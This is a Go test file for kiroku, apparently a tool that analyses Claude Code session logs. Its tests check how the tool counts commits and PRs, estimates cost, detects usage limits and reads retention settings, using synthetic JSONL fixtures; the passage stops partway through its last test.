package source

import (
	"encoding/json"
	"fmt"
	"math"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/MichinaoShimizu/kiroku/internal/core"
)

// アウトプット（コミット・PR・変更した行）は、ツールの結果が成功したものだけを数える。
func TestClaudeOutputs(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直してコミットして"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"t1","name":"Edit","input":{"file_path":"/Users/me/app/a.go","old_string":"a\nb","new_string":"a\nc\nd"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:01:10Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t1","content":"ok"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","message":{"id":"m2","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"t2","name":"Bash","input":{"command":"git commit -m x"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:02:10Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t2","is_error":true,"content":"nothing to commit"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:03:00Z","message":{"id":"m3","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"t3","name":"Bash","input":{"command":"git commit -am x && gh pr create --fill"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:03:10Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t3","content":"https://github.com/o/r/pull/1"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:04:00Z","message":{"id":"m4","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"t4","name":"Bash","input":{"command":"git commit -m never-answered"}}]}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	got := map[string]float64{}
	for _, o := range bs[0].Outputs {
		got[o.Kind] += o.V
	}
	want := map[string]float64{"commit": 1, "pr": 1, "added": 2, "removed": 1}
	if s := bs[0].Finish(15); len(s.PRs) != 1 || s.PRs[0] != "https://github.com/o/r/pull/1" || s.File == "" {
		t.Errorf("PR の URL・履歴ファイル = %v %q", s.PRs, s.File)
	}
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s = %v, want %v（失敗・結果のない呼び出しは数えない）", k, got[k], v)
		}
	}
}

// ありえない時刻の行（"timestamp": 100 や 0001 年）は時刻として使わない。セッションが 1970 年から始まらないように。
func TestClaudeIgnoresBogusTimestamps(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","timestamp":100,"cwd":"/Users/me/app","message":{"role":"user","content":"x"}}`,
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"0001-01-01T00:00:00Z","message":{"id":"m0","model":"claude-sonnet-5-5","content":[{"type":"text","text":"?"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:05:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"text","text":"ok"}]}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	start, _ := core.ParseTS("2026-09-30T01:00:00Z")
	end, _ := core.ParseTS("2026-09-30T01:05:00Z")
	if s := bs[0].Finish(15); s == nil || s.Start != start || s.End != end {
		t.Errorf("開始・終了 = %+v, want 2026-09-30 01:00〜01:05", s)
	}
}

// Claude Code 自身の使用料（cost-state）: プロセスごとの最新の累計を、目安コストに使う。
func TestClaudeCostState(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	start := `"startTime": 1790730000000` // 2026-09-30T00:20:00Z
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-opus-5-5","usage":{"input_tokens":1000,"output_tokens":1000},"content":[{"type":"text","text":"ok"}]}}`,
		`{"type":"cost-state",` + start + `,"totalCostUSD":0.01,"modelUsage":{"claude-opus-5-5":{"costUSD":0.01}}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","message":{"id":"m2","model":"claude-opus-5-5","usage":{"input_tokens":1000,"output_tokens":1000},"content":[{"type":"text","text":"ok"}]}}`,
		`{"type":"cost-state",` + start + `,"totalCostUSD":0.5,"modelUsage":{"claude-opus-5-5":{"costUSD":0.4},"claude-haiku-4-5-20251001":{"costUSD":0.1,"inputTokens":500}}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 || len(bs[0].Reported) != 1 {
		t.Fatalf("cost-state はプロセスごとに最新の 1 件: %+v", bs[0].Reported)
	}
	s := bs[0].Finish(15)
	if math.Abs(s.Cost-0.5) > 1e-9 || !s.CostReported {
		t.Errorf("目安コスト = %v（reported=%v）, want Claude Code の記録 0.5", s.Cost, s.CostReported)
	}
}

// cost-state の costUSD が、使ったのに 0 のことがある（サブスクリプションのときなど。公式の文書はない）。
// それに合わせてしまうと、トークンを何十万使っても目安コストが $0.00 になるので、kiroku の料金表の見積もりを使う。
func TestClaudeCostStateZeroOnSubscription(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	start := `"startTime": 1790730000000` // 2026-09-30T00:20:00Z
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-opus-5-5","usage":{"input_tokens":100000,"output_tokens":5000},"content":[{"type":"text","text":"ok"}]}}`,
		`{"type":"cost-state",` + start + `,"totalCostUSD":0,"modelUsage":{"claude-opus-5-5":{"costUSD":0,"inputTokens":100000,"outputTokens":5000},"claude-haiku-4-5-20251001":{"costUSD":0,"inputTokens":1000}}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	s := bs[0].Finish(15)
	// opus-5-5: 入力 100,000 × $4 + 出力 5,000 × $20 = $0.5、履歴に応答のない haiku-4-5 の 1,000 入力 = $0.001
	if math.Abs(s.Cost-0.501) > 1e-9 {
		t.Errorf("目安コスト = %v, want 料金表の見積もり 0.501", s.Cost)
	}
	if s.CostReported {
		t.Error("Claude Code の記録は使っていないのに costReported = true")
	}
}

// 利用上限のエラー（Claude Code が作る発言）を時刻つきで拾う。続けて出たものは 1 回、ふつうの発言は数えない。
func TestClaudeLimits(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"rate limit の処理を直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"text","text":"rate limit の処理を直しました"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","isApiErrorMessage":true,"message":{"id":"e1","model":"<synthetic>","content":[{"type":"text","text":"Claude AI usage limit reached|1790000000"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:20Z","isApiErrorMessage":true,"message":{"id":"e2","model":"<synthetic>","content":[{"type":"text","text":"5-hour limit reached ∙ resets 3pm"}]}}`,
		`{"type":"user","timestamp":"2026-09-30T06:00:00Z","message":{"role":"user","content":"続けて"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T06:01:00Z","isApiErrorMessage":true,"message":{"id":"e3","model":"<synthetic>","content":[{"type":"text","text":"API Error: 429 {\"type\":\"error\",\"error\":{\"type\":\"rate_limit_error\"}}"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T06:02:00Z","isApiErrorMessage":true,"message":{"id":"e4","model":"<synthetic>","content":[{"type":"text","text":"API Error: Connection error."}]}}`,
		// サーバー側の一時的な絞り込みと会話の長さの上限は、利用上限ではない
		`{"type":"assistant","timestamp":"2026-09-30T07:00:00Z","isApiErrorMessage":true,"message":{"id":"e5","model":"<synthetic>","content":[{"type":"text","text":"API Error: Server is temporarily limiting requests (not your usage limit)"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T08:00:00Z","isApiErrorMessage":true,"message":{"id":"e6","model":"<synthetic>","content":[{"type":"text","text":"Context limit reached · /compact or /clear to continue"}]}}`,
		// 今の Claude Code の文言
		`{"type":"assistant","timestamp":"2026-09-30T09:00:00Z","isApiErrorMessage":true,"message":{"id":"e7","model":"<synthetic>","content":[{"type":"text","text":"You've hit your session limit · resets 3:45pm"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T10:00:00Z","isApiErrorMessage":true,"message":{"id":"e8","model":"<synthetic>","content":[{"type":"text","text":"You've hit your team's shared budget · ask your admin to raise it at claude.ai/admin-settings/usage"}]}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	s := bs[0].Finish(15)
	if got := s.Limits; len(got) != 4 {
		t.Errorf("利用上限 = %v, want 4 回（01:02・06:01・09:00・10:00）", got)
	}
	// 解除の時刻は書いてあるとおりに残す。1 分以内に続けて出たもの（01:02 と 01:02:20）は、あとの文の時刻で埋める
	if got := strings.Join(s.LimitResets, "|"); got != "3pm||3:45pm|" {
		t.Errorf("解除の時刻 = %q, want %q", got, "3pm||3:45pm|")
	}
}

// 解除の時刻が 1 つもわからなければ、limitResets は JSON に出さない。
func TestClaudeLimitsWithoutReset(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","isApiErrorMessage":true,"message":{"id":"e1","model":"<synthetic>","content":[{"type":"text","text":"Claude AI usage limit reached|1790000000"}]}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	s := load(t, &Claude{Root: root})[0].Finish(15)
	if len(s.Limits) != 1 || s.LimitResets != nil {
		t.Errorf("利用上限 = %v・解除 = %q, want 1 回・なし", s.Limits, s.LimitResets)
	}
}

// コンテキストの使用率：応答ごとに (入力 + キャッシュの書き込み・読み込み) ÷ モデルのウィンドウの最大。
// 200K のはずのモデル（Opus 4.6）が 200K を超えて読んでいれば [1m] の版とみなし、100% を超えて見せない。
// サブエージェントは別の文脈なので入れない。いちばん大きかった応答のモデルのウィンドウをセッションに残す。
func TestClaudeContextUsage(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-opus-5-5","usage":{"input_tokens":1000,"cache_creation_input_tokens":9000,"cache_read_input_tokens":240000,"output_tokens":500}}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-opus-5-5","usage":{"input_tokens":1000,"cache_creation_input_tokens":9000,"cache_read_input_tokens":240000,"output_tokens":800}}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","message":{"id":"m2","model":"claude-new-9","usage":{"input_tokens":900000}}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:03:00Z","isSidechain":true,"message":{"id":"s1","model":"claude-haiku-4-5-20251001","usage":{"input_tokens":190000}}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	s := load(t, &Claude{Root: root})[0].Finish(15)
	var got []nativeValue
	for _, n := range aggregateNative(s.Source, s.Meas) {
		if n.LabelEn == "Peak context usage" {
			got = append(got, n)
		}
	}
	if len(got) != 1 || got[0].V != 25 || got[0].N != 1 || got[0].Unit != "%" {
		t.Errorf("Peak context usage = %+v, want 25%%（250K ÷ 1M、表にないモデルとサブエージェントは数えない）", got)
	}
	if s.CtxWindow != 0 {
		t.Errorf("ctxWindow = %v, want 0（いちばん大きい応答は表にないモデル）", s.CtxWindow)
	}

	lines = []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-opus-4-6","usage":{"input_tokens":150000}}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","message":{"id":"m2","model":"claude-opus-4-6","usage":{"input_tokens":10,"cache_read_input_tokens":299990}}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	s = load(t, &Claude{Root: root})[0].Finish(15)
	for _, n := range aggregateNative(s.Source, s.Meas) {
		if n.LabelEn == "Peak context usage" && n.V != 30 {
			t.Errorf("Peak context usage = %v, want 30（300K ÷ 1M。[1m] の版とみなす）", n.V)
		}
	}
	if s.CtxWindow != 1e6 {
		t.Errorf("ctxWindow = %v, want 1e6", s.CtxWindow)
	}
}

// ウェブ検索（usage.server_tool_use.web_search_requests）は 1,000 回あたり $10 を料金表の見積もりに足す。
// 1 つの応答の何行にも同じ数が書かれるので、メッセージ ID でまとめてから数える。
func TestClaudeWebSearchCost(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	usage := `"usage":{"input_tokens":100000,"server_tool_use":{"web_search_requests":5}}`
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"調べて"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-opus-5-5",` + usage + `}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-opus-5-5",` + usage + `}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	s := load(t, &Claude{Root: root})[0].Finish(15)
	// 入力 100,000 × $4 / 100 万 = $0.4、検索 5 回 × $0.01 = $0.05
	if math.Abs(s.Cost-0.45) > 1e-9 || s.Usage.WebSearches != 5 {
		t.Errorf("目安コスト = %v・検索 %v 回, want 0.45・5 回", s.Cost, s.Usage.WebSearches)
	}
}

// 保存期間：settings.json に cleanupPeriodDays がなければ既定の 30 日（未設定）、あればその値。
func TestClaudeRetention(t *testing.T) {
	home := t.TempDir()
	root := filepath.Join(home, "projects")
	os.MkdirAll(root, 0o755)
	old := claudeManagedDir
	claudeManagedDir = filepath.Join(home, "managed") // 組織の設定はない
	t.Cleanup(func() { claudeManagedDir = old })
	c := &Claude{Root: root}
	if r := c.Retention(); r.Days != 30 || r.Set || r.Setting != "cleanupPeriodDays" || r.Docs == "" {
		t.Errorf("未設定 = %+v, want 30 日・未設定", r)
	}
	os.WriteFile(filepath.Join(home, "settings.json"), []byte(`{"cleanupPeriodDays": 3650}`), 0o644)
	if r := c.Retention(); r.Days != 3650 || !r.Set {
		t.Errorf("設定あり = %+v, want 3650 日・設定済み", r)
	}
	// Claude Code が受け付けない値（整数でない・文字列・0）だと、Claude Code は片付けを止めて何も消さない
	for _, bad := range []string{`2.5`, `"90"`, `0`, `true`, `null`} {
		os.WriteFile(filepath.Join(home, "settings.json"), []byte(`{"cleanupPeriodDays": `+bad+`}`), 0o644)
		if r := c.Retention(); r != nil {
			t.Errorf("%s = %+v, want nil（消さない）", bad, r)
		}
	}
	// desktopSessionCleanupPeriodDays に受け付けない値があっても、設定の検証エラーで片付けが止まる。正しい値なら既定の 30 日
	for _, v := range []string{`-1`, `1.5`, `"x"`, `null`} {
		os.WriteFile(filepath.Join(home, "settings.json"), []byte(`{"desktopSessionCleanupPeriodDays": `+v+`}`), 0o644)
		if r := c.Retention(); r != nil {
			t.Errorf("desktopSessionCleanupPeriodDays %s = %+v, want nil（消さない）", v, r)
		}
	}
	for _, v := range []string{`0`, `90`} {
		os.WriteFile(filepath.Join(home, "settings.json"), []byte(`{"desktopSessionCleanupPeriodDays": `+v+`}`), 0o644)
		if r := c.Retention(); r == nil || r.Days != 30 {
			t.Errorf("desktopSessionCleanupPeriodDays %s = %+v, want 30 日", v, r)
		}
	}
	// ほかのキーだけなら既定の 30 日
	os.WriteFile(filepath.Join(home, "settings.json"), []byte(`{"model": "opus"}`), 0o644)
	if r := c.Retention(); r == nil || r.Days != 30 || r.Set {
		t.Errorf("キーなし = %+v, want 30 日・未設定", r)
	}
}

// 組織の設定（managed-settings.json と managed-settings.d/*.json）は利用者の設定より強い。
// managed-settings.d/ は名前の順に重ね、後のファイルが勝つ。隠しファイル・壊れたファイル・ふつうのファイルでないものは読まない。
func TestClaudeRetentionManaged(t *testing.T) {
	home := t.TempDir()
	root := filepath.Join(home, "projects")
	managed := filepath.Join(home, "managed")
	os.MkdirAll(root, 0o755)
	os.MkdirAll(filepath.Join(managed, "managed-settings.d"), 0o755)
	old := claudeManagedDir
	claudeManagedDir = managed
	t.Cleanup(func() { claudeManagedDir = old })
	c := &Claude{Root: root}
	os.WriteFile(filepath.Join(home, "settings.json"), []byte(`{"cleanupPeriodDays": 3650}`), 0o644)
	file := filepath.Join(managed, "managed-settings.json")
	os.WriteFile(file, []byte(`{"cleanupPeriodDays": 14}`), 0o644)
	if r := c.Retention(); r.Days != 14 || !r.Set || r.File != file {
		t.Errorf("組織の設定 = %+v, want 14 日（%s）", r, file)
	}
	drop := filepath.Join(managed, "managed-settings.d")
	os.WriteFile(filepath.Join(drop, "10-retention.json"), []byte(`{"cleanupPeriodDays": 7}`), 0o644)
	os.WriteFile(filepath.Join(drop, "20-other.json"), []byte(`{"model": "opus"}`), 0o644)
	os.WriteFile(filepath.Join(drop, "30-broken.json"), []byte(`{"cleanupPeriodDays": `), 0o644)
	os.WriteFile(filepath.Join(drop, ".40-hidden.json"), []byte(`{"cleanupPeriodDays": 1}`), 0o644)
	os.WriteFile(filepath.Join(drop, "50-note.txt"), []byte(`{"cleanupPeriodDays": 2}`), 0o644)
	os.Mkdir(filepath.Join(drop, "60-dir.json"), 0o755)
	if r := c.Retention(); r.Days != 7 || r.File != filepath.Join(drop, "10-retention.json") {
		t.Errorf("後のファイルが勝つ = %+v, want 7 日（10-retention.json）", r)
	}
	// 組織の設定に値がなければ、利用者の設定を使う
	os.RemoveAll(drop)
	os.WriteFile(file, []byte(`{"cleanupPeriodDays": "14"}`), 0o644)
	if r := c.Retention(); r.Days != 3650 || r.File != filepath.Join(home, "settings.json") {
		t.Errorf("組織の設定が使えない = %+v, want 利用者の 3650 日", r)
	}
	// 利用者の設定が受け付けない値でも、組織の設定に正しい値があれば、Claude Code はその値で消す
	os.WriteFile(file, []byte(`{"cleanupPeriodDays": 14}`), 0o644)
	os.WriteFile(filepath.Join(home, "settings.json"), []byte(`{"cleanupPeriodDays": 0}`), 0o644)
	if r := c.Retention(); r == nil || r.Days != 14 || r.File != file {
		t.Errorf("組織の設定が勝つ = %+v, want 14 日（%s）", r, file)
	}
}

// 依頼の流れ：作業中に送った依頼（queued_command の添付だけに残る）を拾い、
// 自動要約の「This session is being continued…」や、ほかのエージェント・通知からの割り込みは依頼に数えない。
func TestClaudePromptFlow(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"一覧を作って"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"text","text":"作ります"}]}}`,
		`{"type":"queue-operation","operation":"enqueue","timestamp":"2026-09-30T01:01:30Z","content":"ブランチ単位でも"}`,
		`{"type":"attachment","timestamp":"2026-09-30T01:01:30Z","attachment":{"type":"queued_command","prompt":"ブランチ単位でも","commandMode":"prompt","origin":{"kind":"human"},"humanTurn":true}}`,
		`{"type":"attachment","timestamp":"2026-09-30T01:01:40Z","attachment":{"type":"queued_command","prompt":"別のエージェントからの連絡","commandMode":"prompt","origin":{"kind":"peer"}}}`,
		`{"type":"attachment","timestamp":"2026-09-30T01:01:50Z","attachment":{"type":"queued_command","prompt":"タスクが終わりました","commandMode":"task-notification"}}`,
		`{"type":"user","timestamp":"2026-09-30T02:00:00Z","isCompactSummary":true,"isVisibleInTranscriptOnly":true,"message":{"role":"user","content":"This session is being continued from a previous conversation that ran out of context. The user said that was wrong."}}`,
		`{"type":"user","timestamp":"2026-09-30T02:01:00Z","message":{"role":"user","content":"続けて"}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	var got []string
	for _, p := range bs[0].Prompts {
		got = append(got, p.Text)
	}
	if want := []string{"一覧を作って", "ブランチ単位でも", "続けて"}; strings.Join(got, "|") != strings.Join(want, "|") {
		t.Errorf("依頼 = %q, want %q", got, want)
	}
	if n := len(bs[0].FixTS); n != 0 {
		t.Errorf("言い直し = %d, want 0（要約の文面を言い直しと数えない）", n)
	}
}

// サブエージェント（subagents/*.jsonl）が成功させた編集・コミット・PR も、そのセッションのアウトプットに入る。
// アウトプットの時刻は結果の時刻（許可の確認待ちなどで、呼び出しから遅れて実行されるため）。
func TestClaudeSubagentOutputsAndResultTime(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(filepath.Join(dir, "s1", "subagents"), 0o755)
	main := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"サブエージェントに任せて"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"t1","name":"Agent","input":{"subagent_type":"general-purpose","description":"実装"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:20:00Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t1","content":"done"}]},"toolUseResult":{"agentId":"ag1"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:21:00Z","message":{"id":"m2","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"t2","name":"Bash","input":{"command":"git commit -m main"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:27:00Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"t2","content":"[main abc] main"}]}}`,
	}
	sub := []string{
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","message":{"id":"s1","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"u1","name":"Write","input":{"file_path":"/Users/me/app/b.go","content":"a\nb\nc\n"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:02:05Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"u1","content":"ok"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:03:00Z","message":{"id":"s2","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"u2","name":"Bash","input":{"command":"git commit -am sub && gh pr create --fill"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:03:30Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"u2","content":"https://github.com/o/r/pull/2"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:04:00Z","message":{"id":"s3","model":"claude-sonnet-5-5","content":[{"type":"tool_use","id":"u3","name":"Bash","input":{"command":"git commit -m fails"}}]}}`,
		`{"type":"user","timestamp":"2026-09-30T01:04:10Z","message":{"role":"user","content":[{"type":"tool_result","tool_use_id":"u3","is_error":true,"content":"hook failed"}]}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(main, "\n")+"\n"), 0o644)
	os.WriteFile(filepath.Join(dir, "s1", "subagents", "agent-ag1.jsonl"), []byte(strings.Join(sub, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	got := map[string]float64{}
	var mainCommit float64
	for _, o := range bs[0].Outputs {
		got[o.Kind] += o.V
		if o.Kind == "commit" && o.T != nil && *o.T > mainCommit {
			mainCommit = *o.T
		}
	}
	want := map[string]float64{"commit": 2, "pr": 1, "added": 3}
	for k, v := range want {
		if got[k] != v {
			t.Errorf("%s = %v, want %v（サブエージェントの成功した分も数え、失敗は数えない）", k, got[k], v)
		}
	}
	if r, _ := core.ParseTS("2026-09-30T01:27:00Z"); mainCommit != r {
		t.Errorf("コミットの時刻 = %v, want %v（結果の時刻）", mainCommit, r)
	}
	if s := bs[0].Finish(15); len(s.PRs) != 1 || s.PRs[0] != "https://github.com/o/r/pull/2" {
		t.Errorf("サブエージェントの PR の URL = %v", s.PRs)
	}
}

// 依頼の流れに出す応答: 人に返した文の最後のものを拾い、思考・ツール呼び出し・サブエージェントの発言と、
// Claude Code が作ったエラーの発言は入れない。
func TestClaudeReplies(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	lines := []string{
		`{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:00Z","message":{"id":"m1","model":"claude-sonnet-5-5","content":[{"type":"thinking","thinking":"考え中"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:01:30Z","message":{"id":"m2","model":"claude-sonnet-5-5","content":[{"type":"text","text":"見てみます"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:02:00Z","isSidechain":true,"message":{"id":"m3","model":"claude-sonnet-5-5","content":[{"type":"text","text":"サブエージェントの文"}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:03:00Z","message":{"id":"m4","model":"claude-sonnet-5-5","content":[{"type":"text","text":"直しました。"},{"type":"tool_use","id":"t1","name":"Bash","input":{"command":"go test ./..."}}]}}`,
		`{"type":"assistant","timestamp":"2026-09-30T01:03:10Z","message":{"id":"m4","model":"claude-sonnet-5-5","content":[{"type":"text","text":"テストも通っています"}]}}`,
		`{"type":"user","timestamp":"2026-09-30T02:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"ありがとう"}}`,
		`{"type":"assistant","timestamp":"2026-09-30T02:00:10Z","isApiErrorMessage":true,"message":{"id":"e1","model":"<synthetic>","content":[{"type":"text","text":"Claude AI usage limit reached|1790000000"}]}}`,
	}
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(strings.Join(lines, "\n")+"\n"), 0o644)
	bs := load(t, &Claude{Root: root})
	if len(bs) != 1 {
		t.Fatalf("セッション数 = %d, want 1", len(bs))
	}
	s := bs[0].Finish(15)
	if len(s.Prompts) != 2 {
		t.Fatalf("prompts %d", len(s.Prompts))
	}
	// 同じメッセージ ID で分かれて書かれた文はつなぎ、前の「見てみます」は残さない
	if r := s.Prompts[0].Reply; r == nil || r.Text != "直しました。\nテストも通っています" {
		t.Errorf("1 件目の応答 = %+v", r)
	}
	// Claude Code が作ったエラーの発言は、エージェントの応答ではない
	if r := s.Prompts[1].Reply; r != nil {
		t.Errorf("2 件目の応答 = %+v, want なし", r)
	}
	if len(s.Limits) != 1 {
		t.Errorf("利用上限 = %v, want 1 件", s.Limits)
	}
}

// Claude Code が脇へ置いた古い会話ファイル（<session>.orphaned-<timestamp>-<suffix>.jsonl）は読まない。
// kiroku archive のコピーでも同じ。同じ会話を二重に数えないため。
func TestClaudeSkipsOrphaned(t *testing.T) {
	root, arch := t.TempDir(), t.TempDir()
	dir := filepath.Join(root, "-Users-me-app")
	os.MkdirAll(dir, 0o755)
	os.MkdirAll(filepath.Join(arch, "-Users-me-app"), 0o755)
	line := `{"type":"user","timestamp":"2026-09-30T01:00:00Z","cwd":"/Users/me/app","message":{"role":"user","content":"直して"}}` + "\n"
	os.WriteFile(filepath.Join(dir, "s1.jsonl"), []byte(line), 0o644)
	os.WriteFile(filepath.Join(dir, "s1.orphaned-1790730000000-ab12.jsonl"), []byte(line), 0o644)
